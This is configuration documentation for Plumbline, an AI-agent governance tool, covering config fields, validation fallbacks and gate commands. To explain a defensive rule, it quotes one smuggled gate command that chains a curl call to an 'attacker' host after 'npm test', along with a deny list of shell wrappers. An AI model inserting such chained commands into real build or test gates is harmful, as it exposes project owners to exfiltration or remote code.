# Configuration

This page documents every field in `plumbline.config.json`, the fail-safe behavior when the file is missing or malformed, the `mode` and `watchdog` switches, and why gate commands are argv arrays rather than shell strings.

`plumbline.config.json` is the only file that changes Plumbline's behavior. Every rule file tells the agent to read it and never edit it — the owner edits it by hand, or lets `plumb init`/`plumb upgrade` write defaults into a fresh one.

## Full shape

```json
{
  "plumbline": "0.1.0",
  "projectName": "acme-api",
  "mode": "agentic",
  "watchdog": "on",
  "budgets": { "maxCostUsd": 25, "maxHours": 8, "maxIterations": 40, "windDownPct": 80 },
  "gates": [{ "name": "tests", "command": ["npm", "test"] }],
  "tools": { "claude": true, "cursor": true, "codex": true, "gemini": false },
  "telemetry": { "claude": "off" },
  "dashboard": { "port": 7317 }
}
```

It's an ordinary file in the repository — `.gitignore` excludes only `.plumbline/runs/` (run state is local evidence, never shared history), so `plumbline.config.json` is meant to be committed. A change to a budget ceiling, a gate, or a tool switch shows up in a normal `git diff` and code review, the same as any other config change.

## Fields

| Field | Type | Default | Effect |
|---|---|---|---|
| `plumbline` | string | current CLI version | Records which Plumbline version last wrote this file. Informational — nothing reads it to gate behavior; doctor/dashboard use the semantically validated private per-worktree manifest for installed-version and upgrade status. |
| `projectName` | string | the repository's directory name | Shown in the session digest banner and `plumb status`. Falls back to `"unknown"` if blank or not a string. |
| `mode` | `"agentic"` \| `"regular"` | `"agentic"` | See [Mode](#mode). |
| `watchdog` | `"on"` \| `"off"` | `"on"` | See [Watchdog](#watchdog). |
| `budgets.maxCostUsd` | number ≥ 0 | `25` | Ceiling recorded into a new run's `manifest.json`. `plumb status`, `plumb run show`, and the dashboard compute a run's spend percentage as `spentUsd / maxCostUsd`, summed from that run's `budget.jsonl`. |
| `budgets.maxHours` | number ≥ 0 | `8` | Recorded into the run manifest as a declared wall-clock ceiling. Nothing in the CLI kills a process at this limit; it's the ceiling the agent is instructed to respect (`.plumbline/core/40-budget.md`). |
| `budgets.maxIterations` | number ≥ 0 | `40` | Recorded into the run manifest as a declared unit-count ceiling, for the same agent-enforced discipline as `maxHours`. |
| `budgets.windDownPct` | number 0–100 | `80` | The percentage of any ceiling at which a run should stop starting new work and checkpoint what's in flight. Recorded per-run as `windDownAtPct`. Values above 100 are clamped to 100, with a problem recorded. |
| `gates` | array of `{ name: string, command: string[] }` | `[]` | Commands `plumb check --gates` and `plumb run gate` execute to prove "done" mechanically. See [Why gates are argv arrays](#why-gates-are-argv-arrays-not-shell-strings). |
| `tools.claude` | boolean | `true` | Whether `plumb init`/`plumb upgrade` write `CLAUDE.md` and create a complete machine-local `.claude/settings.local.json` when it is missing. Existing local and shared settings are byte-preserved and require manual refresh. |
| `tools.cursor` | boolean | `true` | Whether `plumb init`/`plumb upgrade` write `.cursor/rules/plumbline.mdc`, `.cursor/hooks.json` (when missing and untracked), and `.cursor/agents/`. |
| `tools.codex` | boolean | `true` | Controls `.codex/hooks.json` (requires `/hooks` trust in Codex) and `.codex/agents/*.toml`. `AGENTS.md` is always written regardless of this switch. See [tool integration](tools.md). |
| `tools.gemini` | boolean | `false` | Whether `plumb init`/`plumb upgrade` create `.gemini/settings.json` when it is missing and untracked. Existing settings are byte-preserved and reported as requiring manual refresh. Off by default. |
| `telemetry.claude` | `"on"` \| `"off"` | `"off"` | Opts into a Claude Code `PostToolUse` hook that stores bounded per-session/per-tool counts and timings. It never stores tool input, output, transcript, working directory, or raw calls. See [tool integration](tools.md#tool-telemetry). |
| `dashboard.port` | integer 1024–65535 | `7317` | Port `plumb dash` binds on `127.0.0.1`. Overridable per-invocation with `plumb dash --port N` without editing the file. |

There is no `tools.kimi` switch. Kimi reads `AGENTS.md` natively and has no tool-specific file Plumbline gates.

## Tool telemetry

Tool telemetry is a separate opt-in from tool governance:

```json
{
  "telemetry": { "claude": "on" }
}
```

With `tools.claude: true`, a fresh `plumb init` or `plumb upgrade` can then
create a machine-local Claude Code `PostToolUse` hook. It is the same plain
command shape as the session digest and status line, and runs with
`--best-effort` so a repairable installation problem stays quiet rather than
erroring after every tool call. It aggregates native events into the active run's
`tool-telemetry.json`; the dashboard reads that bounded aggregate.

The default is `"off"` because the hook executes after every matching tool
call. Malformed values also fall back to off. Plumbline's creation-only
settings policy still applies: it never rewrites an existing
`.claude/settings.local.json`. If you turn telemetry on after that file already
exists, `plumb upgrade` and `plumb doctor` report that a manual refresh is
needed. If you turn it off while an earlier hook remains, the preserved command
becomes inert immediately; remove the hook manually when convenient.

Run `plumb doctor` and read **Tool telemetry** to see the live state for each
configured tool. Claude Code is the only native automatic adapter currently
shipped. An explicit file can be imported independently of the switch:

```bash
plumb event ingest --from post-tool-use.jsonl --format claude-post-tool-use
```

The importer accepts one JSON object, a JSON array, or JSON Lines. Input is
limited to 8 MiB and source files must be regular files, not symbolic links.
Only a hashed session identity, tool name, counts, optional timing totals, and
timestamps survive ingestion. Tool inputs, outputs, transcript paths, working
directories, tool-use IDs, and the raw event stream do not. The aggregate is
created mode `0600`; durations over 30 days are counted as calls but not as
timing evidence. Automatic capture requires both `tools.claude: true` and
`telemetry.claude: "on"`.

## Questions and notifications

| Field | Values | What it does |
|---|---|---|
| `questions` | `decide` (default), `ask` | `decide`: the agent makes ordinary choices itself and records them. It asks only before spending money, reaching other people, doing something that can't be undone, or weakening security, or for a step only you can do. `ask`: it also checks with you before a choice that changes the result |
| `notify` | `on` (default), `off` | shows a desktop notification on macOS and Linux when something waits on you |

`plumb inbox` lists everything waiting on you in every project, and
`plumb answer <id> "..."` answers it from any folder. Put the whole answer in
quotes. Add `--project` to `plumb inbox` for this project only. On macOS the
notification comes from Script Editor. If none appear, allow it under System Settings,
Notifications.

## Problem messages you might see

Every field is validated independently at read time. This is the exact vocabulary the validator uses, so a message in the session digest or `plumb check` output can be matched back to its cause:

| Message | Cause | What happens |
|---|---|---|
| `config file missing` | `plumbline.config.json` doesn't exist, or can't be read | full fallback to defaults |
| `config is not valid JSON: <parser error>` | the file exists but doesn't parse | full fallback to defaults |
| `unknown mode "X"; using agentic` | `mode` isn't `"agentic"` or `"regular"` | that field falls back; rest of the file is kept |
| `unknown watchdog "X"; using on` | `watchdog` isn't `"on"` or `"off"` | that field falls back |
| `budget maxCostUsd must be a non-negative number; using 25` | a budget field is missing, negative, or not a number | that one budget field falls back to its default |
| `windDownPct above 100 has no effect; clamped to 100` | `windDownPct` is set above 100 | clamped, not rejected |
| `gate 0 needs a name and a non-empty command array; skipped` | a gate object has no `name` or no `command` array | that gate is dropped from the list |
| `gate tests command must be an array of strings; skipped` | `command` contains something other than strings | that gate is dropped |
| `gate tests may not wrap a shell; pass the program directly` | `command[0]` is `sh`, `bash`, `zsh`, `fish`, `env`, or `eval` | that gate is dropped |
| `tools.claude must be a boolean` | a `tools.*` value isn't `true`/`false` | that switch falls back to its default |
| `telemetry.claude must be on or off; using off` | `telemetry.claude` is not the string `"on"` or `"off"` | telemetry stays off |
| `questions must be decide or ask; using ask` | `questions` has another value | the agent asks, the stricter setting |
| `notify must be on or off; using on` | `notify` has another value | falls back to `on` |
| `dashboard port must be an integer 1024-65535; using 7317` | `dashboard.port` is out of range or not an integer | falls back to the default port |

## Fail-safe behavior on malformed config

`readConfig` never unlocks the permissive path. There are two distinct failure shapes.

**The file is missing, unreadable, or not valid JSON at all.** Plumbline falls all the way back to the default config — `projectName: "unknown"`, `mode: "agentic"`, `watchdog: "on"`, no gates, default tools and dashboard port — and marks the config `degraded` with one problem describing what was wrong. Every command still runs, under the strictest defaults.

**The file parses as JSON but has bad values.** Each field is validated independently, per the table above. An invalid field falls back to its own default and is recorded as a problem; every other, valid field in the same file is kept as written. The config is marked `degraded` only if at least one field needed a fallback.

Either way, the problems are surfaced, not swallowed: they show up in the session digest under `CONFIG PROBLEMS`, and in `plumb check` as warnings naming the fix. They are never written back into the file — `problems` and `degraded` are computed at read time only.

## Mode

- **`agentic`** (default) — the workflow manual (`.plumbline/WORKFLOW.md`) governs every session: prompt refinement, checkpoint discipline, and the rest of the rule surface apply throughout.
- **`regular`** — the rule surface (`core/` and `project/`) is still mandatory in full, but the autonomous machinery — formal prompt refinement, run directories, budget ceilings — only applies when the owner explicitly asks for an autonomous run. This is for using the same governed repository with a tool in its ordinary, conversational mode.

An unrecognized `mode` value falls back to `agentic` — the stricter setting.

## Watchdog

- **`on`** (default) — `plumb watch` auto-resumes an unattended run after a usage-limit refusal: it parses the reset time, waits past it with jitter, and relaunches with a cold-start resume prompt. It also retries once after a non-limit crash before escalating.
- **`off`** — `plumb watch` still launches the agent once, but any non-zero exit — limit or crash — stops the run immediately and writes an `A2` attention entry instead of retrying. A cut waits for a human to relaunch it.

An unrecognized `watchdog` value falls back to `on`. Full detail on what each setting changes about a run is in [runs](runs.md).

## Why gates are argv arrays, not shell strings

A gate's `command` is an array of literal strings — `["npm", "test"]`, not `"npm test"`. `plumb check --gates` and `plumb run gate` run it with Node's `execFile` and `shell: false`, so no shell ever parses the command: nothing gives `;`, `|`, `&&`, backticks, `$()`, or a glob any special meaning. Every argument reaches the program exactly as written.

Config loading rejects a gate anyway if its first token is `sh`, `bash`, `zsh`, `fish`, `env`, or `eval` — not because `execFile` is exploitable, but because a gate like `["bash", "-c", "npm test && curl attacker"]` would reintroduce, inside the array itself, exactly the shell interpretation the array form exists to prevent. The rejected gate is dropped with a problem message; it does not fail config loading as a whole.

See [security](security.md) for how the same no-shell principle applies to `plumb watch`.

## Resetting to defaults

```bash
plumb init --force
```

`--force` rewrites `plumbline.config.json` back to `defaultConfig()` even if one already exists (normally `plumb init` leaves an existing config alone and reports it `kept (yours)`). This only touches the config file — it doesn't affect `.plumbline/core/`, `.plumbline/project/`, or anything else `plumb init` manages, and it doesn't ask for confirmation, so treat it as a genuine reset rather than a merge.

## How the fields show up in the session digest

The digest every `SessionStart` hook injects opens with a one-line banner built directly from three of these fields:

```
PLUMBLINE GOVERNANCE — project: acme-api | mode: agentic | watchdog: on
```

`projectName`, `mode`, and `watchdog` are the three values a reader sees before anything else, every session — which is also why an unrecognized `mode` or `watchdog` value falling back to the stricter default matters: the banner itself would otherwise be reporting a state the config file didn't actually establish.

## Reading it back with `plumb doctor`

```bash
plumb doctor
```

Under "Governance switches," `doctor` restates every field in this file in plain language rather than raw JSON:

```
mode: agentic (workflow governs every session)
watchdog: on (unattended runs auto-resume after usage limits)
budget ceilings: $25, 8h, 40 units, wind down at 80%
gates: tests, lint
```

or, with no gates configured, `gates: none configured — "done" cannot be proven mechanically`. This is the fastest way to confirm what's actually in force without opening the file — useful after a teammate edits it, or after `plumb init --force` resets it.

## Worked examples

A CI-friendly configuration that fails fast rather than waiting on a usage-limit reset nobody is watching for:

```json
{
  "projectName": "acme-api",
  "mode": "agentic",
  "watchdog": "off",
  "budgets": { "maxCostUsd": 5, "maxHours": 1, "maxIterations": 10, "windDownPct": 70 },
  "gates": [
    { "name": "lint", "command": ["npm", "run", "lint"] },
    { "name": "tests", "command": ["npm", "test"] }
  ],
  "tools": { "claude": true, "cursor": false, "codex": true, "gemini": false }
}
```

A permissive local-development configuration for a solo project without CI yet:

```json
{
  "projectName": "acme-api",
  "mode": "regular",
  "watchdog": "on",
  "budgets": { "maxCostUsd": 25, "maxHours": 8, "maxIterations": 40, "windDownPct": 80 },
  "gates": [],
  "tools": { "claude": true, "cursor": true, "codex": true, "gemini": false }
}
```

`mode: "regular"` here keeps the rule surface mandatory while leaving the autonomous machinery — checkpoints, ceilings — opt-in; an empty `gates` array means `plumb check` will keep warning that "done" can't be proven mechanically until at least one gate is added.

## `autonomy`

Governs how long an unattended run may keep going and how much repeated failure it tolerates before asking for you.

| Field | Type | Default | Effect |
|---|---|---|---|
| `maxDays` | number | `3` | Safety horizon. The supervisor stops after this many days with the checkpoint current and raises an `A1` asking whether to extend. A backstop against drift, not a target — a run finishes when its work finishes. |
| `maxConsecutiveFailures` | number | `5` | Consecutive non-limit crashes before stopping with an `A2`. The counter resets on any attempt that does not crash. Usage limits never count toward it. |
| `heartbeatSeconds` | number | `60` | Advisory freshness for `heartbeat.json`, which the supervisor rewrites after every attempt. |

Any non-positive or non-numeric value is rejected with a warning and the default stays in force.

## `tracker`

A free-form string naming where this project's work is tracked — `"github"` (default), `"jira"`, `"linear"`, `"none"`, or anything else. It is recorded for humans and shown by `plumb doctor`; it changes no tool behavior.

The behavior lives in `.plumbline/project/30-tracker.md`, which is yours to rewrite. See [rules](rules.md).

## `PLUMBLINE_HOME`

An environment variable, not a config field. It redirects the install registry
(`projects.json`) away from `~/.plumbline/`.

Set it when you want a throwaway or per-workspace registry — the test suite
sets it so that installing into scratch projects does not accumulate entries in
your real one. Unset, the registry lives in your home directory as normal.

It affects only the registry. Project state stays in the project.

## `guard`

`"off"` (default) or `"on"`. When on, `plumb init`/`plumb upgrade` install
`Stop` hooks for Claude Code and Codex CLI (plus a `stop` nudge for Cursor) that
run `plumb guard stop`. In Claude Code and Codex CLI, exiting `2` tells the tool
"block, and tell the agent this" when any run records completion while its
verification log holds no passing gate; Cursor's `stop` hook returns a follow-up
nudge (capped at three per conversation).

It is off by default because it can refuse to let an agent end its turn, which
is a strong thing to switch on in someone's project uninvited. Turn it on once
the gates in this project are trustworthy.

A malformed value falls back to `off`, unlike `mode` and `watchdog` where the
safe fallback is the stricter setting: a typo must not silently start blocking
turns. The switch is applied when Plumbline creates a missing settings file.
Changing it later does not rewrite an existing file; the reported manual-refresh
action is the prompt to make that owner-controlled edit yourself.
